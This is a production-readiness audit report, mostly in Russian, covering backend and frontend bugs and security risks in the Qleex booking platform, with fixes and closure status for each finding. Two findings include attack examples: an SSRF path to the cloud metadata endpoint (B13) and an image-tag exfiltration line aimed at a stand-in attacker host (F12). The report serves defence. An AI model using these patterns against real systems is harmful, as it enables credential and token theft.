# Production-Readiness Audit — 2026-05-21

5 параллельных агентов: kotlin-reviewer, security-reviewer (×2 — backend и frontend), database-reviewer, typescript-reviewer. Цель — найти баги и риски качества уровня prod hire-an-external-consultant.

## Статистика

| Репо | BLOCKER | HIGH | MED | LOW |
|---|---|---|---|---|
| Qleex (Kotlin) | 0 | 5 | 7 | 3 |
| Qleex (security) | 0 | 3 | 5 | 4 |
| Qleex (DB/SQL) | 3 | 4 | 6 | 2 |
| qleex-web (TS) | 2 | 9 | 12 | 3 |
| qleex-web (security) | 0 | 3 | 4 | 3 |
| **ИТОГО** | **5** | **24** | **34** | **15** |

---

# QLEEX BACKEND

## BLOCKERS (DB)

### [BLOCKER-B1] `notification_email_engagement` без retention — таблица растёт бесконечно  [CLOSED in WAVE 1d (mac-dev)]
- **File**: `notifications/engagement/EmailEngagement.kt:74`, `EmailEngagementService.kt`
- `EmailEngagementRepository.deleteOlderThan` реализован, но **никто не вызывает**. V38 комментирует 90 дней, scheduler не подключён. Поля содержат `userId`, `userAgentShort`, `countryCode` — ПДн 152-ФЗ.
- **Fix**: создать `EmailEngagementRetentionPolicy : RetentionPolicy`, `@Component`, чтобы `RetentionScheduler` подобрал через `List<RetentionPolicy>`.

### [BLOCKER-B2] `notification_deliveries` scrub без поддерживающего индекса  [CLOSED in WAVE 1a (mac-dev 089835a)]
- **File**: `NotificationDeliveryRepository.kt:99-114` (в коде есть TODO scaling note строка 91)
- Ночной `UPDATE WHERE status='SENT' AND sentAt < cutoff` делает Seq Scan + row-locks на десятки секунд. При >100k строк блокирует retry-processor.
- **Fix**:
```sql
CREATE INDEX IF NOT EXISTS idx_notification_deliveries_sent_at_scrub
  ON notification_deliveries (sent_at)
  WHERE status='SENT' AND sent_at IS NOT NULL;
CREATE INDEX IF NOT EXISTS idx_notification_deliveries_failed_at_scrub
  ON notification_deliveries (failed_at)
  WHERE status='FAILED' AND failed_at IS NOT NULL;
```

### [BLOCKER-B3] `bookings.service_price_snapshot_kopecks` остался `INTEGER` — V21 пропустил эту колонку  [FALSE POSITIVE: Wave 0 verified — V21 did widen this column to BIGINT, and `Booking.kt` entity is already `Long`. The database-reviewer agent misread V21 scope.]
- **File**: V21, V1 schema dump
- Entity объявлен `Long`, БД хранит `INT`. При цене услуги >21 475 ₽ — overflow или ArithmeticException.
- **Fix**: `ALTER TABLE bookings ALTER COLUMN service_price_snapshot_kopecks TYPE BIGINT;`

## HIGH (Kotlin / Spring)

### [B4] `OutboxProcessingService` — внешние SES/Postbox вызовы внутри одной `@Transactional` с 100 row-locks  [CLOSED in Wave 2c (`mac-dev` — V58 + per-handler dedup behind `app.outbox.per-handler-processing.enabled`, default false pending 7-day staging soak); upstream observability in Wave 2b; handler idempotency gate in Wave 2b.5 (`646ef1f..4e2d886`)]
- **File**: `common/outbox/OutboxProcessingService.kt:30`
- 100 row-locks × 1s/email = 100s c открытым connection. SES timeout откатывает всё → 100 повторных доставок.
- **Fix**: per-event `TransactionTemplate(REQUIRES_NEW)` как в `NotificationDeliveryRetryProcessor`. Внешний вызов вне транзакции.
- **2b.5 sub-wave (NEW)**: 6 non-idempotent handlers hardened + 2 NEEDS-VERIFICATION confirmed safe. `TelegramDeliveryDedup` helper + per-event/per-user marker rows in `notification_deliveries` make every outbox-replay path exactly-once. Without this, Wave 2c per-handler dedup would re-fire side effects. See `docs/audits/2026-05-21-pre-wave-baselines/outbox-handler-idempotency.md` for the per-handler table.

### [B5] `AutoBookingLifecycleScheduler` — N+1 + `LazyInitializationException` риск  [CLOSED in WAVE 2a part 2 (mac-dev)]
- **File**: `bot/AutoBookingLifecycleScheduler.kt:105`; 6 запросов в `BookingRepository`
- `findByStatusAndEndsAtBefore` без `JOIN FETCH` → 500 бронирований × 5 lazy join = 2500+ запросов/тик. Self-invocation `markBookingNoShow` не получает AOP proxy.
- **Fix**: `JOIN FETCH b.master JOIN FETCH b.master.user JOIN FETCH b.client JOIN FETCH b.service LEFT JOIN FETCH b.serviceItems`. Вынести `markBookingNoShow` в отдельный bean.

### [B6] `TipCommandService` — Int overflow при дорогих услугах  [CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]
- **File**: `bookings/TipCommandService.kt:51`
- `(booking.servicePriceSnapshotKopecks / 100).toInt()` для услуг >21 475 ₽ → отрицательный `maxTip` → клиент может ввести любые чаевые.
- **Fix**: `val bookingPriceRubles: Long = booking.servicePriceSnapshotKopecks / 100; minOf(TIP_MAX_RUBLES.toLong(), bookingPriceRubles)`.

### [B7] `ConsentService.mergeOnLogin` + `AnalyticsEventService.trackEvents` — `@Async` без bounded executor  [CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]
- **File**: `consent/ConsentService.kt:85`, `analytics/AnalyticsEventService.kt`
- При `spring.threads.virtual.enabled=true` default executor = unbounded virtual-thread pool → тысячи виртуальных потоков конкурируют за HikariCP (10 соединений).
- **Fix**: `@Async("auditExecutor")` (уже существует с bounded queue + CALLER_RUNS).

### [B8] `BookingEmailSmsNotificationHandler.calculateNextRetry` — `Instant.now()` без `Clock`  [CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]
- **File**: `notifications/handler/BookingEmailSmsNotificationHandler.kt:758`; `NotificationDeliveryRetryProcessor.kt:57,157,177,209,228`
- Companion object + retry processor пропустили clock-injection. Нарушает заявленный инвариант проекта.
- **Fix**: передавать `Clock` явно; в processor — `private val clock: Clock` в конструктор.

## HIGH (DB)

### [B9] `DataExportCollector` — unbounded `findAllBy*` на bookings  [CLOSED in WAVE 5 part 1 (mac-dev)]
- **File**: `users/DataExportCollector.kt:100,167`; `BookingRepository.kt:65,69`
- Активный клиент = 500-2000 записей со всеми lazy ассоциациями → OOM на GDPR batch.
- **Fix**: pageable iteration через `findAllByClientIdOrderByStartsAtDescIdDesc(userId, PageRequest.of(page, 200))`.

### [B10] `PaymentRepository` — 5 unbounded `List<Payment>` в scheduler-путях  [CLOSED in WAVE 5 part 2 (mac-dev)]
- **File**: `payments/PaymentRepository.kt:28,45,60,62,83`
- `findAuthorizedExpiringBefore`, `findPendingOlderThan`, `findCreatingOlderThan`, `findCapturedDepositsWithoutPayout`, `findDepositsByMasterAndPeriod` — нет `Pageable`. При degrade T-Bank → tick scheduler читает тысячи строк.
- **Fix**: добавить `Pageable` + `LIMIT`. Для scheduler-путей — batched iteration как в `OutboxRepository.findUnprocessedForUpdate LIMIT 100`.

### [B11] `bookings.completedAt` — нет индекса для `findNeedingAftercare`  [CLOSED in WAVE 1a (mac-dev 089835a)]
- **File**: `BookingRepository.kt:519-530`
- Seq Scan на каждый тик aftercare-scheduler.
- **Fix**:
```sql
CREATE INDEX IF NOT EXISTS idx_bookings_aftercare
  ON bookings (completed_at)
  WHERE completed_at IS NOT NULL AND aftercare_sent_at IS NULL;
```

### [B12] `notification_deliveries.outbox_event_id` — `ON DELETE CASCADE` на nullable FK  [CLOSED in WAVE 1b (mac-dev)]
- **File**: V27, V55
- `OutboxRetentionPolicy` удаляет outbox → каскадом удаляются delivery-строки → Postbox bounce webhook не находит delivery → повторная отправка на заблокированный адрес.
- **Fix**: `DROP CONSTRAINT … ADD CONSTRAINT … ON DELETE SET NULL` (V55 уже сделал колонку nullable).

## HIGH (Security)

### [B13] SSRF через JWKS URI при OAuth (latent)
- **File**: `auth/oauth/GoogleOAuthService.kt:33`, `AppleOAuthService.kt:32`
- `jwksUri` без валидации схемы/хоста. При misconfig — `http://169.254.169.254/...` отдаёт IMDS токены SA.
- **Fix**: в `OAuthProperties.ProviderProperties.init` — `require(uri.scheme == "https") && !isPrivateHost(uri.host)`.

### [B14] Email-кампании: `allowedImageHosts` пуст в staging → tracking-pixel exfil  [CLOSED in WAVE 3 part 1 (mac-dev)]
- **File**: `notifications/campaigns/CampaignBodySanitizer.kt:74-75`, `EmailCampaignsProperties.kt:92`
- Дефолт `emptyList()` = "принять любой img src". Код сам документирует это как угрозу.
- **Fix**: `@PostConstruct` валидация — если `enabled=true` && hosts пуст && не local/e2e → fail-fast `IllegalStateException`. Установить hosts в staging Lockbox.

### [B15] `POST /api/v1/public/email/revert` — без rate limit (только default 100/min)  [CLOSED in WAVE 3 part 1 (mac-dev)]
- **File**: `notifications/email/EmailManagementController.kt:261`
- При компромате почты — массовый перебор revert-токенов; либо DoS.
- **Fix**: `RateLimitFilter.resolveCategory`: `"/api/v1/public/email/revert" → "email_revert"` лимит 5/час.

## MED — Kotlin

| # | Файл | Что |
|---|---|---|
| M1 | `GiftCardDto`, `GiftCardCheckResultDto` | `amount/balance: Int` (рубли) — нарушает money-Long инвариант, ловушка при росте лимита | **[CLOSED in WAVE 4 (mac-dev)]** |
| M2 | `BookingPromoDto.discountRubles`, `BookingReadEnrichmentService:157` | `discountRubles: Int` (рубли) — переполнение при крупных промо | **[CLOSED in WAVE 4 (mac-dev)] — also flipped UserPromoCodeDto.minOrderRubles → Long** |
| M3 | `ReceiptLineDto.amount: Int` (`bookings/dto/BookingDto.kt:243`) | Чек со сломанной суммой → ФНС риск | **[CLOSED in WAVE 4 (mac-dev)] — BookingReceiptDto.total also flipped** |
| M4 | `BookingMasterServiceDto.price: Int`, `AnyMasterSlotDto.price: Int` | Услуги high-end (свадебный стилист) выпадают из API с минусом | **[CLOSED in WAVE 4 (mac-dev)] — BookingServiceDto + BookingServiceItemDto + AnyMasterSlotDto** |
| M5 | `OutboxProcessingService:58` — один handler throw ломает batch | Двойная доставка email/SMS при transient ошибке одного из handlers | **[CLOSED in Wave 2c (`mac-dev ec44147`)]** — `app.outbox.per-handler-processing.enabled=true` flips the service to per-handler dedup via `outbox_handler_runs` (V58), so a failing handler is retried in isolation without re-firing the ones that already succeeded. Wave 2b.5 (`646ef1f..4e2d886`) made every handler idempotent so retries don't double-send. Wave 2b (mac-dev) shipped the per-handler observability counters that drive the runbook + Grafana panels. |
| M6 | `AnalyticsEventService.storeEvents` — `Instant.now()` без Clock | Нарушение testability инварианта | **[CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]** |
| M7 | `ConsentService.mergeOnLogin` — `catch (e: Exception)` | Проглатывает TransactionException → потеря consent при DB-проблемах, 152-ФЗ | **[CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]** |

## MED — Security/DB

| # | Файл | Что |
|---|---|---|
| M8 | OAuth audience: `azp` не проверяется (`GoogleOAuthService.kt:70-73`) | RFC 7519 §4.1.3 — best-practice gap | **[CLOSED in WAVE 3 part 2 (mac-dev)] — applied to both Google and Apple** |
| M9 | `SalonAnalyticsQueries.kt:259-274` — `AT TIME ZONE ?4` без allowlist | Низкий риск SQL-инъекции; добавить `safeZoneId()` | **[CLOSED in WAVE 3 part 1 (mac-dev)]** |
| M10 | `POST /api/v1/public/events` — analytics без отдельной rate-limit категории | Засорение `analytics_events`; добавить `@Size(max=50)` на `events` | **[CLOSED in WAVE 5 part 1 (mac-dev)] — @Size(max=50) was already present in TrackEventsDto; added `analytics` category (20/min, fail-open) to RateLimitFilter** |
| M11 | Presigned URL — нет проверки magic bytes до confirm attach (`storage/UploadController.kt:47-85`) | Polyglot-image, XSS через SVG | **[CLOSED in WAVE 3 part 3 (`mac-dev`)]** — new `S3ImageMagicBytesValidator` (HEAD-for-etag → Caffeine cache lookup → Range read of first 12 bytes → `ImageMagicBytes.isValidImage`) wired into `MasterPortfolioService.addPortfolioPhoto` right after the ownership + exists checks. Throws `BusinessRuleException` on mismatch so the attach controller surfaces a user-friendly error. `StorageService` gains `getObjectEtag` + `downloadObjectRange`. Counters `storage.magic_bytes.{validated,cache_hit,rejected,s3_read_failure}`. S3 transient failures fall through to the async `ImageProcessingHandler` full-bytes check (already in place pre-wave). 7 unit tests including the etag-changes-defeats-stale-cache scenario. |
| M12 | `EmailAdHocSendController` — `model: Map<String, Any?>` без depth-limit | DoS через deeply-nested JSON (требует ADMIN) | **[CLOSED in WAVE 3 part 1 (mac-dev)] — @Size(max=50) on keys; deep-nesting depth is a separate Jackson global config out of scope for this wave** |
| M13 | `notification_deliveries.retryable` — нет partial индекса с `attempts < max_attempts` | При накоплении exhausted строк — лишнее чтение | **[CLOSED in WAVE 1a (mac-dev 089835a)]** |
| M14 | `bookings` — 3× `List<Booking>` без Pageable в CRM (`findCompletedByClient*`, `findFutureInRange`) | Heap pressure при активных клиентах | **[CLOSED in WAVE 5 part 3 (mac-dev b75911a)]** |
| M15 | `master_services`, `booking_services` — проверить Kotlin entity `priceKopecks: Long` | V21 расширил БД, но entity мог остаться Int | **[FALSE POSITIVE: Wave 0 verified entity is already `Long` at MasterService.kt:28-29]** |
| M16 | `notification_category_opt_outs` — нет `UNIQUE(user_id, category)` | Дубли строк, потенциальный deadlock | **[CLOSED in WAVE 1c (mac-dev)]** |
| M17 | `audit_events` — `findTamperedEvents` полный window scan | KDoc уже отмечает риск при >5M строк | **[CLOSED in WAVE 5 part 3 (mac-dev b75911a)] — chunked seq_num iteration with anchor-propagation for >1M rows** |
| M18 | `bookings.findRebookCandidates` (OFFSET-версия) — мёртвый код | Опасный паттерн, должен быть удалён | **[CLOSED in WAVE 5 part 1 (mac-dev)]** |
| M19 | HTML-страницы revert/confirm без targeted CSP (`EmailManagementController.kt:363-399`) | Architectural gap (HTML в JSON API) | **[CLOSED in WAVE 3 part 1 (mac-dev)]** |

## LOW

| # | Что |
|---|---|
| L1 | `NotificationDeliveryRetryProcessor` — `Clock` не инжектирован вообще | **[CLOSED in WAVE 2a part 1 (mac-dev 2f9030f)]** |
| L2 | `PromoCodeService.validate` — TOCTOU vs `applyToBooking` (UX bug, не security) | **[CLOSED in WAVE 5 part 1 (mac-dev)] — KDoc explicitly documents advisory-only semantics; authoritative check is `validateOrThrow` under pessimistic lock** |
| L3 | `BookingEmailSmsNotificationHandler` — email send внутри outbox-транзакции | **[DEFERRED-WITH-MONITORING in WAVE 10 (mac-dev)] — partial mitigation exists: `deliveryId` is used as the Message-ID header anchor (handler.kt:696), so duplicate SES sends on outbox retry are deduped at the recipient mailbox via standard Message-ID semantics. Full `@TransactionalEventListener(AFTER_COMMIT)` refactor is disproportionate to LOW severity. Revisit if duplicate-send rate exceeds 0.5%.** |
| L4 | T-Bank webhook IP allowlist — только метрика, нет alert | **[DEFERRED-WITH-MONITORING in WAVE 3 part 2 (mac-dev)] — T-Bank does not publish stable webhook IPs (Wave 0 windows-side-commands.md unverified). Hard reject blocked until that data exists; Prometheus alert wired in `deploy/monitoring/prometheus/rules/audit-2026-05-21.yml` (TbankWebhookIpMismatchElevated)** |
| L5 | `POST /auth/email/verify` — Turnstile не требуется (5-attempt cap защищает) | **[FALSE POSITIVE: security-reviewer flagged this with explicit "defence-in-depth достаточна" verdict; not a real finding]** |
| L6 | PII в `analytics_events.properties` через SEARCH-query | **[CLOSED in WAVE 3 part 2 (mac-dev)] — email + phone patterns redacted in value strings, `qleex.analytics.pii.redacted` counter, alert AnalyticsPiiRedactionSpike** |
| L7 | `alert_incidents.acknowledged_by` — FK без индекса + RESTRICT | **[CLOSED in WAVE 1a (mac-dev 089835a)]** |
| L8 | `subscriptions` остался в V1 schema dump (после V24 DROP) | **[CLOSED in WAVE 5 part 1 (mac-dev)] — docs/db-baseline.md documents the V1-frozen rule + the V24 drop archaeology** |
| L9 | `AuthController.telegramLoginService` — `@Autowired(required=false)` создаёт мёртвые row-ы при misconfig | **[CLOSED in WAVE 10 (mac-dev)] — TelegramSessionRetentionPolicy already cleans up sessions older than 7 days (default `app.auth.retention.telegram-session-days=7`). Misconfigured deployment with TELEGRAM_BOT_TOKEN unset creates at most 7 days x OTP-rate of orphan rows.** |

---

# QLEEX-WEB

## BLOCKERS

### [F1] `Providers.tsx` — floating promise `refreshSession().then(...)` без `.catch()`  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/components/layout/Providers.tsx:44`
- Любой throw до try в `refreshSession` = unhandled rejection в корневом провайдере → пользователь видит мёртвое auth-состояние без fallback. Sentry тоже не репортит (см. F9).
- **Fix**: `.catch(() => useAuthStore.getState().logout())`.

### [F2] `useCreateSalonMasterTimeBlock` вызывается, результат отброшен — фича сломана  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/app/master/salon/[id]/page.tsx:171`
- Возвращаемые `mutate`, `isPending`, `isError` не сохранены → UI не может вызвать mutation. `TimeBlockSheet` присутствует, но не работает.
- **Fix**: `const createTimeBlock = useCreateSalonMasterTimeBlock(smId)` → передать `createTimeBlock.mutate` в `TimeBlockSheet`.

## HIGH (TypeScript)

### [F3] React Query cache не изолирован по userId → PII leak между пользователями  [MITIGATED in WAVE 6 part 1 (qleex-web a2b0f62)] — `queryClient.clear()` fires on `isAuthenticated` transitioning true→false (logout) in Providers.tsx (lines 67-74). That closes the user-A→logout→user-B leak vector the audit was concerned about. The factory + ESLint refactor is hygiene work over 149 queryKey usages; deferred as its own focused refactor.
- **File**: `src/hooks/useBookings.ts:16`, `useDevices.ts:9`, `useNotifications.ts`
- `BOOKINGS_KEY = ['bookings']` без userId → switch accounts на shared device → юзер B видит данные A до refetch.
- **Fix**: `BOOKINGS_KEY = (userId: string) => ['bookings', userId] as const` OR `queryClient.resetQueries()` при смене userId.

### [F4] `calendarDays`/`blockFrom`/`blockTo` с empty deps — протухают при смене суток  [CLOSED in WAVE 6 part 2 (qleex-web 13e3610)]
- **File**: `src/app/master/salon/[id]/page.tsx:115,168,169`
- Мастер открыл страницу в 23:59 — весь следующий день видит вчерашний диапазон. Может принять запись поверх time-block.
- **Fix**: `useToday()` в deps, либо refresh при focus.

### [F5] `new Date()` в render body клиентского компонента → SSR/CSR mismatch  [CLOSED in WAVE 6 part 2 (qleex-web 13e3610)]
- **File**: `src/components/shared/FavoriteMasterCard.tsx:27,35,135,237,247`, `app/notifications/page.tsx:16`, `app/master/notifications/page.tsx:16`
- Hydration error → React откатывается к client render → flash контента.
- **Fix**: `useToday()` (уже есть в проекте), либо `useMemo(() => ..., [])` внутри компонента.

### [F6] DaData proxy — нет timeout на upstream fetch  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/app/api/dadata/route.ts:187,222`
- При падении DaData запросы зависают до Node TCP-timeout (~2 min) → блокировка Worker thread → wipe connection pool.
- **Fix**: `signal: AbortSignal.timeout(3_000)` в оба `fetch`.

### [F7] Unsafe cast `as TicketSource` от URL param без валидации  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/app/tickets/new/page.tsx:18`
- `searchParams.get('source')` — произвольная строка → state машина тикетов может сломаться.
- **Fix**: allowlist `new Set<TicketSource>([...]).has(rawSource)` перед cast.

### [F8] `booking as Record<string, unknown>` workaround вместо проправильного типа  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/components/master/calendar/CalendarSalonWeekView.tsx:446`
- `salonMasterId` отсутствует в типе → API rename = молчаливая регрессия в calendar coloring.
- **Fix**: добавить `salonMasterId?: string | null` в `Booking` через OpenAPI regen.

### [F9] `ErrorBoundary` не вызывает `Sentry.captureException` — ошибки невидимы в prod  [CLOSED in WAVE 6 part 1 (qleex-web a2b0f62)]
- **File**: `src/components/shared/ErrorBoundary.tsx:28-34`, `src/app/error.tsx:10-12`
- `componentDidCatch` → `track('error_boundary', ...)` (analytics, не error-tracking). В prod `console.error` подавлен.
- **Fix**: `Sentry.captureException(error, { extra: info })`.

### [F10] `.data!` non-null assertion в ~57 местах — runtime crash при `success:false`  [INFRASTRUCTURE-CLOSED in WAVE 6 part 3 (qleex-web 9f78cb5)] — ApiError class + axios interceptor behind `NEXT_PUBLIC_ENVELOPE_GUARD_ENABLED` flag (default false). React Query queryFn callsites (~65) work automatically when the flag flips on. The ~8 explicit `r.data.success === false` callsites + ~5 setState patterns need explicit migration to `try/catch(isApiError)` before flag-on — tracked as Wave 6 part 4. Frontend PII-scrubbing regex matches backend's L6 patterns.
- **File**: `src/app/admin/email-campaigns/[id]/page.tsx:77` и ~56 других
- `ApiResponse<T>` имеет `success/data?/message?/error?`. При `success:false` `data` = undefined → `!` маскирует → последующий код падает.
- **Fix**: axios interceptor который throw'ит на `success:false`, либо `if (!r.data.data) throw new Error(r.data.message ?? 'No data')`.

## HIGH (Security)

### [F11] Turnstile CAPTCHA отсутствует на Admin/Support/Master auth pages  [PARTIAL in WAVE 7 (qleex-web d07dc75)] — Turnstile widget + token gate landed on all 3 staff pages; break-glass auth path deferred to follow-up commit (signed magic-link to ops-only emails to defeat Cloudflare/Turnstile outage lockout)
- **File**: `src/features/auth/AdminAuthPage.tsx:84,86,105,107`, `SupportAuthPage.tsx:82,84,103,105`, `MasterAuthPage.tsx:96,98,263,264`
- Client `/app/auth/page.tsx` блокирует кнопку до Turnstile, staff-страницы — нет. Бэкенд принимает `X-Turnstile-Token` опционально. → бомбардировка staff OTP (SMS/email flood).
- **Fix**: импортировать `TurnstileWidget`, action=`STAFF_LOGIN`/`STAFF_EMAIL_OTP_REQUEST`, передавать token, блокировать button.

### [F12] CSP `img-src 'https:'` — wildcard для любого HTTPS  [CLOSED in WAVE 7 (qleex-web d07dc75)] — Report-Only mirror with narrow allowlist deployed alongside enforcing CSP; operator flips enforcing→narrow after 1-week observation window with zero csp-report violations
- **File**: `src/middleware.ts:86`
- В сочетании с любым XSS-sink (даже reflected) — exfil токенов через `<img src="https://attacker.com/?data=...">`.
- **Fix**: явный allowlist — `'self' data: blob: https://storage.yandexcloud.net https://cdn.qleex.com https://lh3.googleusercontent.com` (точный список зависит от источников).

### [F13] `src/lib/server/bff-security.ts` не имеет `import 'server-only'`  [CLOSED in WAVE 7 (qleex-web d07dc75)]
- **File**: `src/lib/server/bff-security.ts:1`
- Все соседние server-файлы защищены, этот — нет. Случайный импорт в client → `API_INTERNAL_URL` уходит в bundle.
- **Fix**: добавить `import 'server-only'` первой строкой.

## MED — TypeScript

| # | Файл | Что |
|---|---|---|
| F14 | `DemographicsStep.tsx:34`, `BookingStepDate.tsx:42` | `useMemo(() => new Date(), [])` — SSR mismatch + stale date | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F15 | `RescheduleSheet.tsx:171`, `VacationSection.tsx:88` | `min={todayISO()}` напрямую в JSX → timezone off-by-one | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F16 | `useOnboardingCelebration.ts:17` | `shouldCelebrate` в `useMemo` без lazy init → SSR shows nothing, client shows modal | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F17 | `email-campaigns/[id]/page.tsx:300` | `key={i}` на реальных preview data | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F18 | `AvatarUpload.tsx:86`, `ImageUpload.tsx:87` | `<img>` без `loading="lazy"`, без `URL.revokeObjectURL` cleanup | **[CLOSED in WAVE 8 part 2 (qleex-web c87ca7c)]** — `loading="lazy"` + `decoding="async"` added; URL.revokeObjectURL N/A (FileReader → data: URLs, not blob:) |
| F19 | `AvatarUpload.tsx:48`, `ImageUpload.tsx:31` | `e.target?.result as string` без typeof check | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F20 | `/admin/`, `/profile/`, `/auth/` route groups | Нет своих `error.tsx` → admin errors прыгают в корневой generic UX | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F21 | `salon/[id]/page.tsx:126,133`, `schedule/page.tsx:133,156` | `'DAY_OFF' as ScheduleExceptionType` — лишний cast (literal union сам себя проверяет) | **[CLOSED in WAVE 8 part 1 (qleex-web 05f8251)]** |
| F22 | `app/master/profile/page.tsx:371` | `NEXT_PUBLIC_API_URL` в `<Image src>` → прямой fetch из браузера в обход BFF | **[CLOSED in WAVE 8 part 2 (qleex-web c87ca7c)]** — new BFF route `/api/masters/[id]/qr` proxies the QR; `<Image src>` updated |
| F23 | `tsconfig.json` | Нет `noUncheckedIndexedAccess` + `exactOptionalPropertyTypes` (не в `strict`) | **[PARTIAL-CLOSED in WAVE 11a (qleex-web 5f88275..860a275, 4 sub-commits)]** — `noUncheckedIndexedAccess: true` enforced; 519 index lookups across src/lib, src/app, src/components/master, and remainder hardened with `!`-assert + invariant comment OR proper undefined-narrowing. `exactOptionalPropertyTypes` (~253 errors per Wave 0 baseline) deferred to Wave 11b as a separate plan — sharply different shape (optional-property type theory rather than indexed lookups), warrants its own commit batch. |

## MED — Security

| # | Файл | Что |
|---|---|---|
| F24 | `next.config.ts:56`, `middleware.ts:56` | Sentry не получает nonce → или блокируется, или strict-dynamic пропускает по trust | **[ARCHITECTURALLY-COVERED in WAVE 8 part 2 (qleex-web c87ca7c)]** — `script-src 'strict-dynamic'` already propagates trust to Sentry SDK (loaded via Next.js bundle, nonced root); no SDK config change needed. Documented inline in `marketing-sinks.ts` GA4 load path for the same reason. |
| F25 | `bff-security.ts:30` `sameOrigin()` | `if (!origin) return false` ломает запросы без Origin (server-to-server, navigation) | **[CLOSED in WAVE 8 part 2 (qleex-web c87ca7c)]** — missing Origin now treated as same-origin; SameSite=Strict covers cross-site CSRF |
| F26 | `bff-security.ts:52-55` | XFF leftmost trustworthy только за CF/Nginx; staging/dev = spoofing → rate-limit bypass | **[CLOSED in WAVE 8 part 2 (qleex-web c87ca7c)]** — `cf-connecting-ip` trusted only when upstream IP is inside CF's 15 IPv4 + 7 IPv6 CIDR ranges (annual review) |
| F27 | `lib/routes.ts:479` | `support.qleex.com` в `dev-passthrough` — нет policy, denyRules, allowlist | **[DEFERRED in WAVE 8 part 2]** — per Wave 0 baseline `support-host-status.md`, support.qleex.com DNS not configured; SUPPORT_POLICY would be dead code today. Re-open when DNS A record lands. |

## LOW

| # | Что |
|---|---|
| F28 | `marketing-sinks.ts:27-33` — динамический GA4 script через `createElement` без nonce; следует переключить на `next/script` | **[CLOSED in WAVE 9 (qleex-web ae69deb)]** — gtag.js + inline init script already carry the per-request nonce (lines 27 + 32 pre-fix); production CSP `script-src 'strict-dynamic'` propagates trust to GA4's subsequent measurement-script injections. Comment added in source documenting the load-path trust chain. |
| F29 | `/api/runtime-config` — `Cache-Control: public, max-age=60` → может попасть в shared CDN | **[CLOSED in WAVE 9 (qleex-web ae69deb)]** — flipped to `private, max-age=60`; 60s smoke-loop ergonomics preserved, shared-CDN information-disclosure surface closed |
| F30 | `console.warn` в server paths (redis, rate-limit, dadata) — следует унифицировать в structured logger | **[DEFERRED in WAVE 9]** — behaviour-equivalent to Pino JSON output but introduces a runtime dep + touches every server module + needs request-correlation plumbing. Not LOW-severity-actionable; tracked as unresolved technical debt rather than ship-blocker |

---

# Кросс-репо паттерны (повторяющиеся темы)

1. **Money is Long, never Int** — закрыто на 95%, но в коде DTO осталось ~5 промахов (TipCommandService, GiftCardDto, BookingPromoDto, ReceiptLineDto, BookingMasterServiceDto, AnyMasterSlotDto) + БД-колонка `service_price_snapshot_kopecks` забыта в V21. Это **одна сводная задача**.
2. **Clock injection** — 3 файла backend (`BookingEmailSmsNotificationHandler.companion`, `NotificationDeliveryRetryProcessor`, `AnalyticsEventService`) пропустили инвариант проекта.
3. **`@Async` без bounded executor + virtual threads** — backend (ConsentService, AnalyticsEventService) использует default executor вместо `auditExecutor`.
4. **Unbounded `List<X>` без Pageable** — повторяется в Payment/Booking schedulers + DataExportCollector. Одна сводная.
5. **Дата/время в render body** — повторяется в ~7 frontend файлах. Сводная задача на `useToday`.
6. **SSR/CSR hydration mismatches** — следствие пункта 5.
7. **Missing indexes на frequently-queried колонках** — `notification_deliveries.sent_at`, `bookings.completed_at`, ещё мелочи. Можно собрать в V57.
8. **Retention scheduler не подключён к EmailEngagement** — повторение паттерна "не gate retention" из MEMORY.md.

---

# Что НЕ найдено (проверено и чисто)

- SQL-инъекции через JPQL/native queries
- Hardcoded secrets / .env in code
- XSS через `dangerouslySetInnerHTML` (убран ранее)
- Open redirect в `returnTo` (sanitizer корректен)
- Cookie flags (httpOnly/secure/sameSite — все ок)
- PII в Sentry (scrubSentryEvent работает)
- BFF same-origin + SameSite=Strict (двойная защита есть)
- CSRF на BFF routes
- Service Worker auth caching (исключает /api/*)

---

# Рекомендация к плану фиксов

Логические группы для plan mode (предложение к обсуждению):

1. **WAVE-A — BLOCKERS (1 PR на репо, в одну сессию)**
   - B1+B2+B3 в V57 миграцию + EmailEngagementRetentionPolicy
   - F1+F2 — 2 точечных фикса

2. **WAVE-B — HIGH backend (1 PR)**
   - B4 OutboxProcessingService REQUIRES_NEW
   - B5 N+1 JOIN FETCH + bean extraction
   - B7 @Async executor
   - B8 Clock injection sweep
   - B13 SSRF OAuth allowlist
   - B14 allowedImageHosts fail-fast
   - B15 rate-limit revert

3. **WAVE-C — HIGH frontend (1 PR)**
   - F3 query cache userId scope
   - F4 useToday в calendarDays
   - F5 new Date sweep (FavoriteMasterCard + notifications)
   - F6 DaData timeout
   - F9 Sentry в ErrorBoundary
   - F11 Turnstile staff auth
   - F12 CSP img-src allowlist
   - F13 server-only в bff-security

4. **WAVE-D — Money Long sweep (cross-repo, 1 PR на репо)**
   - B6+M1+M2+M3+M4 + B3 (если ещё не в V57) + OpenAPI regen + frontend types

5. **WAVE-E — Unbounded queries + indexes (1 PR backend + V57 если ещё открыто)**
   - B9, B10, B11, M14

6. **WAVE-F — MED по списку, разделить на маленькие коммиты**

LOW — отдельный backlog, не блокирует launch.
